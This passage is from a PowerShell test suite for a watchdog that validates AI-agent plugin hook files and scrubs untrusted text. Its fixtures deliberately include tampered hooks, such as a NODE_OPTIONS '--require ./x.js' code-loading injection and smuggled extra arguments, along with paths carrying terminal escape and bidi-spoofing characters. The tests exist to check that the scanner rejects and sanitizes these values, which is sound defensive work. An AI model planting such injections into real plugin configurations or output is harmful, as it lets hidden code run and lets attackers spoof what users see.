    @{ Name = 'Claude: unknown handler prop env';            Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start"],"timeout":10,"env":{"NODE_OPTIONS":"--require ./x.js"}}]}]}}' },
    @{ Name = 'Claude: unknown handler prop shell';          Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start"],"timeout":10,"shell":"cmd"}]}]}}' },
    @{ Name = 'Claude: unknown handler prop async';          Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start"],"timeout":10,"async":true}]}]}}' },
    @{ Name = 'Claude: unknown handler prop statusMessage';  Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start"],"timeout":10,"statusMessage":"hi"}]}]}}' },
    @{ Name = 'Claude: wrong-case handler prop Timeout';     Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start"],"Timeout":10}]}]}}' },
    @{ Name = 'Claude: wrong-case handler prop If';          Json = '{"description":"test","hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","commit-start"],"timeout":10,"If":"Bash(git *)"}]}]}}' },
    @{ Name = 'Claude: unknown group prop env';              Json = '{"description":"test","hooks":{"SessionStart":[{"env":{"X":"1"},"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start"],"timeout":10}]}]}}' },
    @{ Name = 'Claude: wrong-case group prop Matcher';       Json = '{"description":"test","hooks":{"PreToolUse":[{"Matcher":"Bash","hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","commit-start"],"timeout":10}]}]}}' },
    @{ Name = 'Claude: non-string matcher';                  Json = '{"description":"test","hooks":{"PreToolUse":[{"matcher":123,"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","commit-start"],"timeout":10}]}]}}' },
    @{ Name = 'Claude: trailing extra arg after hook name';  Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start","--extra"],"timeout":10}]}]}}' },
    @{ Name = 'Claude: milestone with missing 4th arg';      Json = '{"description":"test","hooks":{"PostToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","milestone"],"timeout":10}]}]}}' },
    @{ Name = 'Claude: milestone with invalid 4th arg evil'; Json = '{"description":"test","hooks":{"PostToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","milestone","evil"],"timeout":10}]}]}}' },
    @{ Name = 'Claude: non-array event value';               Json = '{"description":"test","hooks":{"SessionStart":{"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start"],"timeout":10}]}}}' },
    @{ Name = 'Claude: non-array hooks value';               Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start"],"timeout":10}}]}}' },
    @{ Name = 'Claude: non-array args value';                Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node","args":"${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","timeout":10}]}]}}'; Match = "*non-array 'args'*" },
    @{ Name = 'Claude: root empty array []';                 Json = '[]'; Match = '*hooks.json root must be a JSON object*' },
    @{ Name = 'Claude: root null';                           Json = 'null'; Match = '*hooks.json root must be a JSON object*' },
    @{ Name = 'Claude: root 1-element array';                Json = '[{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start"],"timeout":10}]}]}}]'; Match = '*hooks.json root must be a JSON object*' },
    @{ Name = 'Claude: non-string args element [123]';       Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node","args":[123],"timeout":10}]}]}}'; Match = "*non-string entry in 'args'*" },
    @{ Name = 'Claude: non-string if true';                  Json = '{"description":"test","hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","commit-start"],"timeout":10,"if":true}]}]}}'; Match = "*non-string 'if'*" },
    @{ Name = 'Claude: non-string description 123';          Json = '{"description":123,"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start"],"timeout":10}]}]}}'; Match = "*non-string 'description'*" },
    @{ Name = 'Claude: null handler inside hooks array';     Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":[null]}]}}'; Match = '*invalid hook handler*' }
  )
  $codexCases = @(
    @{ Name = 'Codex: unknown handler prop env';             Json = ('{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":' + $cxSess + ',"timeout":10,"env":{"X":"1"}}]}]}}') },
    @{ Name = 'Codex: unknown handler prop if';              Json = ('{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":' + $cxSess + ',"timeout":10,"if":"Bash"}]}]}}') },
    @{ Name = 'Codex: unknown handler prop args []';         Json = ('{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":' + $cxSess + ',"args":[],"timeout":10}]}]}}') },
    @{ Name = 'Codex: unknown group prop env';               Json = ('{"description":"test","hooks":{"SessionStart":[{"env":{"X":"1"},"hooks":[{"type":"command","command":' + $cxSess + ',"timeout":10}]}]}}') },
    @{ Name = 'Codex: extra word on non-milestone hook';     Json = ('{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":' + $cxExtra + ',"timeout":10}]}]}}') },
    @{ Name = 'Codex: milestone with invalid arg evil';      Json = ('{"description":"test","hooks":{"PostToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":' + $cxEvil + ',"timeout":10}]}]}}') },
    @{ Name = 'Codex: non-array event value';                Json = ('{"description":"test","hooks":{"SessionStart":{"hooks":[{"type":"command","command":' + $cxSess + ',"timeout":10}]}}}') },
    @{ Name = 'Codex: non-array hooks value';                Json = ('{"description":"test","hooks":{"SessionStart":[{"hooks":{"type":"command","command":' + $cxSess + ',"timeout":10}}]}}') },
    @{ Name = 'Codex: string timeout "10"';                  Json = ('{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":' + $cxSess + ',"timeout":"10"}]}]}}'); Match = "*invalid 'timeout'*" },
    @{ Name = 'Codex: zero timeout 0';                       Json = ('{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":' + $cxSess + ',"timeout":0}]}]}}'); Match = "*invalid 'timeout'*" },
    @{ Name = 'Codex: negative timeout -1';                  Json = ('{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":' + $cxSess + ',"timeout":-1}]}]}}'); Match = "*invalid 'timeout'*" },
    @{ Name = 'Codex: null hooks list';                      Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":null}]}}'; Match = '*null hooks list*' },
    @{ Name = 'Codex: null handler inside hooks array';      Json = '{"description":"test","hooks":{"SessionStart":[{"hooks":[null]}]}}'; Match = '*invalid hook handler*' },
    @{ Name = 'Codex: non-string description 123';           Json = ('{"description":123,"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":' + $cxSess + ',"timeout":10}]}]}}'); Match = "*non-string 'description'*" },
    @{ Name = 'Codex: root 1-element array';                 Json = ('[{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":' + $cxSess + ',"timeout":10}]}]}}]'); Match = '*hooks.json root must be a JSON object*' }
  )
  $agyCases = @(
    @{ Name = 'Antigravity: unknown handler prop env';       Json = '{"trailmark":{"SessionStart":[{"type":"command","command":"node ./scripts/trailmark.js --hook session-start","timeout":10,"env":{"X":"1"}}]}}' },
    @{ Name = 'Antigravity: unknown handler prop if';        Json = '{"trailmark":{"SessionStart":[{"type":"command","command":"node ./scripts/trailmark.js --hook session-start","timeout":10,"if":"Bash"}]}}' },
    @{ Name = 'Antigravity: unknown handler prop args []';   Json = '{"trailmark":{"SessionStart":[{"type":"command","command":"node ./scripts/trailmark.js --hook session-start","args":[],"timeout":10}]}}' },
    @{ Name = 'Antigravity: unknown group prop env';         Json = '{"trailmark":{"SessionStart":[{"env":{"X":"1"},"hooks":[{"type":"command","command":"node ./scripts/trailmark.js --hook session-start","timeout":10}]}]}}' },
    @{ Name = 'Antigravity: milestone with missing arg';     Json = '{"trailmark":{"PostToolUse":[{"type":"command","command":"node ./scripts/trailmark.js --hook milestone","timeout":10}]}}' },
    @{ Name = 'Antigravity: milestone with invalid arg';     Json = '{"trailmark":{"PostToolUse":[{"type":"command","command":"node ./scripts/trailmark.js --hook milestone evil","timeout":10}]}}' },
    @{ Name = 'Antigravity: extra arg on non-milestone';     Json = '{"trailmark":{"SessionStart":[{"type":"command","command":"node ./scripts/trailmark.js --hook session-start auto","timeout":10}]}}' },
    @{ Name = 'Antigravity: non-array event value';          Json = '{"trailmark":{"SessionStart":{"type":"command","command":"node ./scripts/trailmark.js --hook session-start","timeout":10}}}' },
    @{ Name = 'Antigravity: non-array hooks value';          Json = '{"trailmark":{"SessionStart":[{"hooks":{"type":"command","command":"node ./scripts/trailmark.js --hook session-start","timeout":10}}]}}' },
    @{ Name = 'Antigravity: root empty array []';            Json = '[]'; Match = '*hooks.json root must be a JSON object*' },
    @{ Name = 'Antigravity: root null';                      Json = 'null'; Match = '*hooks.json root must be a JSON object*' },
    @{ Name = 'Antigravity: root 1-element array';           Json = '[{"trailmark":{"SessionStart":[{"type":"command","command":"node ./scripts/trailmark.js --hook session-start","timeout":10}]}}]'; Match = '*hooks.json root must be a JSON object*' },
    @{ Name = 'Antigravity: string timeout "10"';            Json = '{"trailmark":{"SessionStart":[{"type":"command","command":"node ./scripts/trailmark.js --hook session-start","timeout":"10"}]}}'; Match = "*invalid 'timeout'*" },
    @{ Name = 'Antigravity: zero timeout 0';                 Json = '{"trailmark":{"SessionStart":[{"type":"command","command":"node ./scripts/trailmark.js --hook session-start","timeout":0}]}}'; Match = "*invalid 'timeout'*" },
    @{ Name = 'Antigravity: negative timeout -1';            Json = '{"trailmark":{"SessionStart":[{"type":"command","command":"node ./scripts/trailmark.js --hook session-start","timeout":-1}]}}'; Match = "*invalid 'timeout'*" }
  )

  # 7b. End-to-end -Scan smoke rejection across Claude, Codex, Antigravity, package.json, and marketplace.json.
  $e2eClaude = '{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start"],"timeout":10,"env":{"NODE_OPTIONS":"--require ./x.js"}},{"type":"command","command":"node","args":["${CLAUDE_PLUGIN_ROOT}/scripts/trailmark.js","--hook","session-start","--extra"],"timeout":10}]}]}}'
  $e2eCodex  = '{"description":"test","hooks":{"SessionStart":[{"hooks":[{"type":"command","command":' + $cxSess + ',"args":[],"timeout":10},{"type":"command","command":' + $cxExtra + ',"timeout":10}]}]}}'
  $e2eAgy    = '{"trailmark":{"PostToolUse":[{"type":"command","command":"node ./scripts/trailmark.js --hook milestone","timeout":10}]}}'
  [IO.File]::WriteAllText($n7ClaudePath, $e2eClaude, $qUtf8)
  [IO.File]::WriteAllText($n7CodexPath,  $e2eCodex,  $qUtf8)
  [IO.File]::WriteAllText($n7AgyPath,    $e2eAgy,    $qUtf8)
  [IO.File]::WriteAllText($n7PkgPath,    '[{"private":true,"type":"commonjs"}]', $qUtf8)
  [IO.File]::WriteAllText($n7MarketPath, '[]', $qUtf8)
  $r = Run-WdRaw @('-Scan', '-StateDir', $n7State, '-ClaudeDir', $n7Claude, '-AntigravityDir', $n7Agy, '-NoDefender', '-DryRunAlert')
  $s = Read-Scan $n7State
  Check 'Note 7: end-to-end -Scan rejects Claude hooks.json (env + trailing arg)' ((Has-HookStructNote $s $n7ClaudeRel) -and (Has $s 'HIGH' 'changed' $n7ClaudeRel "*unexpected property 'env'*") -and (Has $s 'HIGH' 'changed' $n7ClaudeRel '*unexpected extra hook arguments*')) (Show $s)
  Check 'Note 7: end-to-end -Scan rejects Codex hooks.json (args [] + extra word)' ((Has-HookStructNote $s $n7CodexRel) -and (Has $s 'HIGH' 'changed' $n7CodexRel "*unexpected property 'args'*") -and (Has $s 'HIGH' 'changed' $n7CodexRel '*unexpected extra hook arguments*')) (Show $s)
  Check 'Note 7: end-to-end -Scan rejects Antigravity hooks.json (milestone missing arg)' ((Has-HookStructNote $s $n7AgyRel) -and (Has $s 'HIGH' 'changed' $n7AgyRel '*unexpected milestone hook arguments*')) (Show $s)
  Check 'Note 7: package.json 1-element array [{"private":true,"type":"commonjs"}] is rejected' (Has $s 'HIGH' 'changed' $n7PkgRel '! package.json is not a JSON object*') (Show $s)
  Check 'Note 7: marketplace.json empty array [] is rejected' (Has $s 'HIGH' 'changed' $n7MarketRel '! marketplace.json root must be a JSON object*') (Show $s)
  [IO.File]::WriteAllText($n7ClaudePath, $n7OrigClaude, $qUtf8)
  [IO.File]::WriteAllText($n7CodexPath,  $n7OrigCodex,  $qUtf8)
  [IO.File]::WriteAllText($n7AgyPath,    $n7OrigAgy,    $qUtf8)
  [IO.File]::WriteAllText($n7PkgPath,    $n7OrigPkg,    $qUtf8)
  [IO.File]::WriteAllText($n7MarketPath, $n7OrigMarket, $qUtf8)

  # 7c. Run all 52 granular hooks.json rejection cases directly in-process via AST-extracted Get-StructureNotes/Get-HookLines.
  & {
    $constVars = @('AllMarketPrefixes', 'MarketPrefixes', 'KnownPlugins', 'CodexHookPrefix', 'ClaudeHookNames', 'CodexHookNames', 'AgyHookNames', 'HookNamesByCopy', 'HookScript', 'TextScanMax')
    foreach ($stmt in @($wdAst.EndBlock.Statements)) {
      if ($stmt -isnot [System.Management.Automation.Language.AssignmentStatementAst]) { continue }
      $lhsVar = ''
      if ($stmt.Left -is [System.Management.Automation.Language.VariableExpressionAst]) {
        $lhsVar = $stmt.Left.VariablePath.UserPath
      } elseif ($stmt.Left -is [System.Management.Automation.Language.IndexExpressionAst] -and $stmt.Left.Target -is [System.Management.Automation.Language.VariableExpressionAst]) {
        $lhsVar = $stmt.Left.Target.VariablePath.UserPath
      }
      if ($constVars -contains $lhsVar) { Invoke-Expression $stmt.Extent.Text }
    }
    $fnNeed = @('Clean-Text', 'Test-InMarket', 'Get-HookLines', 'Get-StructureNotes')
    $fnLoaded = @{}
    foreach ($fn in @($wdAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true))) {
      if (($fnNeed -contains $fn.Name) -and (-not $fnLoaded.ContainsKey($fn.Name))) {
        Invoke-Expression $fn.Extent.Text
        $fnLoaded[$fn.Name] = $true
      }
    }
    $fnMissing = @($fnNeed | Where-Object { -not $fnLoaded.ContainsKey($_) })
    Check 'Note 7: AST-extracted Get-HookLines and Get-StructureNotes loaded cleanly' ($fnMissing.Count -eq 0) ('missing: ' + ($fnMissing -join ', '))
    if ($fnMissing.Count -eq 0) {
      $cleanNotes = @(
        foreach ($n in (Get-StructureNotes $n7ClaudeRel $n7ClaudePath)) { [string]$n }
        foreach ($n in (Get-StructureNotes $n7CodexRel  $n7CodexPath))  { [string]$n }
        foreach ($n in (Get-StructureNotes $n7AgyRel    $n7AgyPath))    { [string]$n }
      )
      Check 'Note 7: in-process Get-StructureNotes accepts all 3 real repo hooks.json files cleanly' ($cleanNotes.Count -eq 0) ($cleanNotes -join ' | ')
      $runStructCases = {
        param($Cases, [string]$RelPath, [string]$FilePath)
        foreach ($c in $Cases) {
          [IO.File]::WriteAllText($FilePath, $c.Json, $qUtf8)
          $notes = @(foreach ($n in (Get-StructureNotes $RelPath $FilePath)) { [string]$n })
          $hasStruct = (@($notes | Where-Object { $_ -and ($_ -notlike '*not valid JSON*') -and ($_ -notlike '*too large or unreadable*') }).Count -gt 0)
          $hasMatch = (-not $c.ContainsKey('Match')) -or (@($notes | Where-Object { $_ -like $c.Match }).Count -gt 0)
          Check ('Note 7: ' + $c.Name + ' is rejected') ($hasStruct -and $hasMatch) ($notes -join ' | ')
        }
      }
      & $runStructCases $claudeCases $n7ClaudeRel $n7ClaudePath
      & $runStructCases $codexCases  $n7CodexRel  $n7CodexPath
      & $runStructCases $agyCases    $n7AgyRel    $n7AgyPath
    }
  }
} finally {
  Remove-Item Env:\JBWD_SAVE -ErrorAction SilentlyContinue
  [IO.File]::WriteAllText($n7ClaudePath, $n7OrigClaude, $qUtf8)
  [IO.File]::WriteAllText($n7CodexPath,  $n7OrigCodex,  $qUtf8)
  [IO.File]::WriteAllText($n7AgyPath,    $n7OrigAgy,    $qUtf8)
  [IO.File]::WriteAllText($n7PkgPath,    $n7OrigPkg,    $qUtf8)
  [IO.File]::WriteAllText($n7MarketPath, $n7OrigMarket, $qUtf8)
}

Step 'Q256 Note 8: Clean-Text control, line-sep, bidi, invisible format, and unpaired surrogate scrubbing'
& {
  $fnCleanAst = @($wdAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Clean-Text' }, $true))
  Check 'Note 8: Clean-Text function exists in trailmark-watchdog.ps1' ($fnCleanAst.Count -eq 1) ('found ' + $fnCleanAst.Count)
  if ($fnCleanAst.Count -eq 1) {
    Invoke-Expression $fnCleanAst[0].Extent.Text
    $n8BadCodes = @(0x2028, 0x2029, 0x061C, 0x2060, 0x2061, 0x2062, 0x2063, 0x2064, 0x2065, 0x200B, 0x202E, 0xFEFF, 0x0007, 0x009B)
    $n8Missed = @()
    foreach ($cp in $n8BadCodes) {
      $cleaned = Clean-Text ('a' + [char]$cp + 'b')
      if ($cleaned -cne 'a?b') { $n8Missed += ('U+' + $cp.ToString('X4')) }
    }
    Check 'Note 8: Clean-Text replaces U+2028/2029/061C/2060-2065/200B/202E/FEFF/0007/009B with ?' ($n8Missed.Count -eq 0) ('missed: ' + ($n8Missed -join ', '))
    $n8Safe = 'hello-123-' + [char]0x00E9
    Check 'Note 8: Clean-Text preserves printable ASCII and accented Unicode' ((Clean-Text $n8Safe) -ceq $n8Safe) (Clean-Text $n8Safe)
    $n8Emoji = [char]::ConvertFromUtf32(0x1F600)
    $n8WithEmoji = 'hi-' + $n8Emoji + '-ok'
    Check 'Note 8: Clean-Text preserves valid surrogate-pair emoji intact' ((Clean-Text $n8WithEmoji) -ceq $n8WithEmoji) (Clean-Text $n8WithEmoji)
    $n8LoneHigh = 'a' + [char]0xD800 + 'b'
    $n8LoneLow  = 'a' + [char]0xDC00 + 'b'
    Check 'Note 8: Clean-Text replaces unpaired high and low surrogates with ?' (((Clean-Text $n8LoneHigh) -ceq 'a?b') -and ((Clean-Text $n8LoneLow) -ceq 'a?b')) ((Clean-Text $n8LoneHigh) + ' / ' + (Clean-Text $n8LoneLow))
  }
}

Step 'Output sanitization: Get-Summary, Show-Status, Invoke-Alert, Send-Alert, and E2E'
$scDir = Join-Path $base 'summary-clean'
New-Item -ItemType Directory -Path $scDir -Force | Out-Null
$scUnitDir = Join-Path $scDir 'unit'
New-Item -ItemType Directory -Path $scUnitDir -Force | Out-Null
$scEsc  = [char]0x001B
$scCr   = [char]0x000D
$scLf   = [char]0x000A
$scRlo  = [char]0x202E
$scLsep = [char]0x2028
$scLhi  = [char]0xD800
$scBad  = $scEsc + '[8m' + $scCr + $scLf + $scRlo + $scLsep + $scLhi
$scBadRx = '[\p{Cc}\p{Cf}\p{Zl}\p{Zp}\u2060-\u206F\uFFFE\uFFFF]|(?<![\uD800-\uDBFF])[\uDC00-\uDFFF]|[\uD800-\uDBFF](?![\uDC00-\uDFFF])'
$scCleanRx = {
  param([string[]]$Lines)
  foreach ($ln in @($Lines)) {
    if ([string]$ln -cmatch $scBadRx) { return $false }
  }
  return $true
}
$scShowUnsafe = {
  param([string[]]$Lines)
  $hits = New-Object System.Collections.ArrayList
  foreach ($ln in @($Lines)) {
    $s = [string]$ln
    if ($s -cmatch $scBadRx) {
      $hex = (($s.ToCharArray() | Where-Object { ([string]$_) -cmatch $scBadRx } | Select-Object -First 8 | ForEach-Object { 'U+' + ([int]$_).ToString('X4') }) -join ',')
      [void]$hits.Add($hex + ' in [' + ($s -replace $scBadRx, '?') + ']')
    }
  }
  return ($hits -join ' | ')
}

# A0. In-process AST-extracted unit tests for Clean-Text and Format-Line edge cases.
& {
  $fnNeed = @('Clean-Text', 'Format-Line')
  $fnLoaded = @{}
  foreach ($fn in @($wdAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true))) {
    if (($fnNeed -contains $fn.Name) -and (-not $fnLoaded.ContainsKey($fn.Name))) {
      Invoke-Expression $fn.Extent.Text
      $fnLoaded[$fn.Name] = $true
    }
  }
  if ($fnLoaded.Count -eq $fnNeed.Count) {
    # A0a. Clean-Text surrogate-pair truncation boundary: must not split a valid surrogate pair before '...'.
    $ctIn = ('a' * 199) + [char]::ConvertFromUtf32(0x1F600)
    $ctOut = Clean-Text $ctIn 200
    $ctNoSplit = ($ctOut.Length -ge 4) -and (-not [char]::IsHighSurrogate($ctOut[$ctOut.Length - 4])) -and ($ctOut -ceq (('a' * 199) + '...')) -and (& $scCleanRx @($ctOut))
    $ctXmlOk = $false; $ctXmlErr = ''
    try {
      $ctDoc = New-Object System.Xml.XmlDocument
      $ctDoc.LoadXml('<toast><text>' + [Security.SecurityElement]::Escape($ctOut) + '</text></toast>')
      $ctXmlOk = ($ctDoc.SelectSingleNode('//text').InnerText -ceq $ctOut)
    } catch { $ctXmlErr = $_.Exception.Message }
    Check 'Sanitize Clean-Text: surrogate-pair truncation boundary avoids lone high surrogate and parses as XML' ($ctNoSplit -and $ctXmlOk) ('len=' + $ctOut.Length + ' xmlErr=' + $ctXmlErr + ' unsafe=' + (& $scShowUnsafe @($ctOut)))

    # A0b. Format-Line surrogate-pair truncation boundary: must not split a valid surrogate pair before '...'.
    $flIn = ('a' * 159) + [char]::ConvertFromUtf32(0x1F600)
    $flOut = Format-Line $flIn
    $flNoSplit = ($flOut.Length -ge 4) -and (-not [char]::IsHighSurrogate($flOut[$flOut.Length - 4])) -and ($flOut -ceq (('a' * 159) + '...')) -and (& $scCleanRx @($flOut))
    Check 'Sanitize Format-Line: surrogate-pair truncation boundary avoids lone high surrogate' $flNoSplit ('len=' + $flOut.Length + ' unsafe=' + (& $scShowUnsafe @($flOut)))

    # A0c. Clean-Text XML-illegal noncharacters U+FFFE and U+FFFF replaced with '?' and valid in XML.
    $ncIn = 'x' + [char]0xFFFE + 'y' + [char]0xFFFF + 'z'
    $ncOut = Clean-Text $ncIn
    $ncXmlOk = $false; $ncXmlErr = ''
    try {
      $ncDoc = New-Object System.Xml.XmlDocument
      $ncDoc.LoadXml('<toast><text>' + [Security.SecurityElement]::Escape($ncOut) + '</text></toast>')
      $ncXmlOk = ($ncDoc.SelectSingleNode('//text').InnerText -ceq 'x?y?z')
    } catch { $ncXmlErr = $_.Exception.Message }
    Check 'Sanitize Clean-Text: replaces XML-illegal noncharacters U+FFFE and U+FFFF with ? and parses as XML' (($ncOut -ceq 'x?y?z') -and $ncXmlOk) ('out=' + (& $scShowUnsafe @($ncOut)) + ' xmlErr=' + $ncXmlErr)
  }
}

# A. In-process AST-extracted unit tests for Get-Summary covering every untrusted field.
& {
  $OnWindows = $true
  $constVars = @('AllMarketPrefixes', 'MarketPrefixes', 'KnownPlugins', 'CodexHookPrefix', 'ClaudeHookNames', 'CodexHookNames', 'AgyHookNames', 'HookNamesByCopy', 'ProgramExt', 'ScriptExt', 'ArchiveExt', 'LayoutRoot', 'LayoutNested')
  foreach ($stmt in @($wdAst.EndBlock.Statements)) {
    if ($stmt -isnot [System.Management.Automation.Language.AssignmentStatementAst]) { continue }
    $lhsVar = ''
    if ($stmt.Left -is [System.Management.Automation.Language.VariableExpressionAst]) {
      $lhsVar = $stmt.Left.VariablePath.UserPath
    } elseif ($stmt.Left -is [System.Management.Automation.Language.IndexExpressionAst] -and $stmt.Left.Target -is [System.Management.Automation.Language.VariableExpressionAst]) {
      $lhsVar = $stmt.Left.Target.VariablePath.UserPath
    }
    if ($constVars -contains $lhsVar) { Invoke-Expression $stmt.Extent.Text }
  }
  $fnNeed = @('Set-Layout', 'New-PathMap', 'Get-Disp', 'Get-Ext', 'Test-InMarket', 'Get-Kind', 'Clean-Text', 'Get-HookLines', 'Get-Summary')
  $fnLoaded = @{}
  foreach ($fn in @($wdAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true))) {
    if (($fnNeed -contains $fn.Name) -and (-not $fnLoaded.ContainsKey($fn.Name))) {
      Invoke-Expression $fn.Extent.Text
      $fnLoaded[$fn.Name] = $true
    }
  }
  $fnMissing = @($fnNeed | Where-Object { -not $fnLoaded.ContainsKey($_) })
  Check 'Sanitize unit: AST-extracted Get-Summary dependencies loaded cleanly' ($fnMissing.Count -eq 0) ('missing: ' + ($fnMissing -join ', '))
  if ($fnMissing.Count -eq 0) {
    Set-Layout $LayoutRoot
    $newInv = {
      return @{
        files = (New-PathMap); paths = (New-PathMap); reparse = (New-PathMap)
        caseClash = New-Object System.Collections.ArrayList
        unreadable = New-Object System.Collections.ArrayList
        ignored = New-Object System.Collections.ArrayList
      }
    }

    # A1. Hooks in <rel>: malicious path + malicious hook event/command.
    $uHookPath = Join-Path $scUnitDir 'hooks-bad.json'
    [IO.File]::WriteAllText($uHookPath, '{"trailmark":{"Bad\u001b[8m\u202e\u2028Ev":[{"type":"command","command":"cmd\u001b[8m\u202e\u2028.exe"}]}}', $qUtf8)
    $inv1 = & $newInv
    $badHookRel = 'plugins/trailmark-antigravity/dir' + $scBad + '/hooks.json'
    $inv1.files[$badHookRel] = @{ sha256 = 'a'; size = 10; attrs = ''; streams = '' }
    $inv1.paths[$badHookRel] = $uHookPath
    $sum1 = @((Get-Summary $inv1 'on') | ForEach-Object { [string]$_ })
    $hdr1 = @($sum1 | Where-Object { $_ -like '  Hooks in *' })
    Check 'Sanitize Get-Summary: Hooks in <rel> scrubs controls/bidi/line-sep/surrogate' ((& $scCleanRx $sum1) -and ($hdr1.Count -eq 1) -and ($hdr1[0] -ceq '  Hooks in plugins\trailmark-antigravity\dir?[8m?????\hooks.json:')) ((& $scShowUnsafe $sum1) + ' || ' + ($sum1 -join ' / '))

    # A2a. Marketplace entry: string name + string source carrying ESC/CR/LF/bidi/U+2028/surrogate.
    $uMktStr = Join-Path $scUnitDir 'mkt-str.json'
    [IO.File]::WriteAllText($uMktStr, '{"plugins":[{"name":"plug\u001b[8m\u001b[1A\r\n\u202e\u2028\ud800end","source":"./plugins/x\u001b[8m\r\n\u202e\u2028\ud800y"}]}', $qUtf8)
    $inv2a = & $newInv
    $inv2a.files['.claude-plugin/marketplace.json'] = @{ sha256 = 'a'; size = 10; attrs = ''; streams = '' }
    $inv2a.paths['.claude-plugin/marketplace.json'] = $uMktStr
    $sum2a = @((Get-Summary $inv2a 'on') | ForEach-Object { [string]$_ })
    $me2a = @($sum2a | Where-Object { $_ -like '  Marketplace entry: *' })
    Check 'Sanitize Get-Summary: Marketplace entry (string name + string source)' ((& $scCleanRx $sum2a) -and ($me2a.Count -eq 1) -and $me2a[0].StartsWith('  Marketplace entry: plug?[8m?[1A????', [StringComparison]::Ordinal) -and $me2a[0].Contains('end -> ./plugins/x?[8m????') -and $me2a[0].EndsWith('y', [StringComparison]::Ordinal)) ((& $scShowUnsafe $sum2a) + ' || ' + ($me2a -join ' / '))

    # A2b. Marketplace entry: string name + nested PSCustomObject source (depth > 2).
    $uMktDeep = Join-Path $scUnitDir 'mkt-deep.json'
    [IO.File]::WriteAllText($uMktDeep, '{"plugins":[{"name":"deep\u001b[8m\u202e\u2028n","source":{"source":"local\u202e","l1":{"l2":{"leaf":"val\u001b[8m\r\n\u202e\u2028\ud800z"}}}}]}', $qUtf8)
    $inv2b = & $newInv
    $inv2b.files['.claude-plugin/marketplace.json'] = @{ sha256 = 'a'; size = 10; attrs = ''; streams = '' }
    $inv2b.paths['.claude-plugin/marketplace.json'] = $uMktDeep
    $sum2b = @((Get-Summary $inv2b 'on') | ForEach-Object { [string]$_ })
    $me2b = @($sum2b | Where-Object { $_ -like '  Marketplace entry: *' })
    Check 'Sanitize Get-Summary: Marketplace entry (nested PSCustomObject source depth > 2)' ((& $scCleanRx $sum2b) -and ($me2b.Count -eq 1) -and $me2b[0].StartsWith('  Marketplace entry: deep?[8m??n -> ', [StringComparison]::Ordinal) -and $me2b[0].Contains('"source":"local?"') -and $me2b[0].Contains('"leaf":"val') -and ($me2b[0] -cmatch '"leaf":"val[^"]*\?[^"]*z"')) ((& $scShowUnsafe $sum2b) + ' || ' + ($me2b -join ' / '))

    # A2c. Marketplace entry: non-string name (object and array) + string source.
    $uMktNonStr = Join-Path $scUnitDir 'mkt-nonstr-name.json'
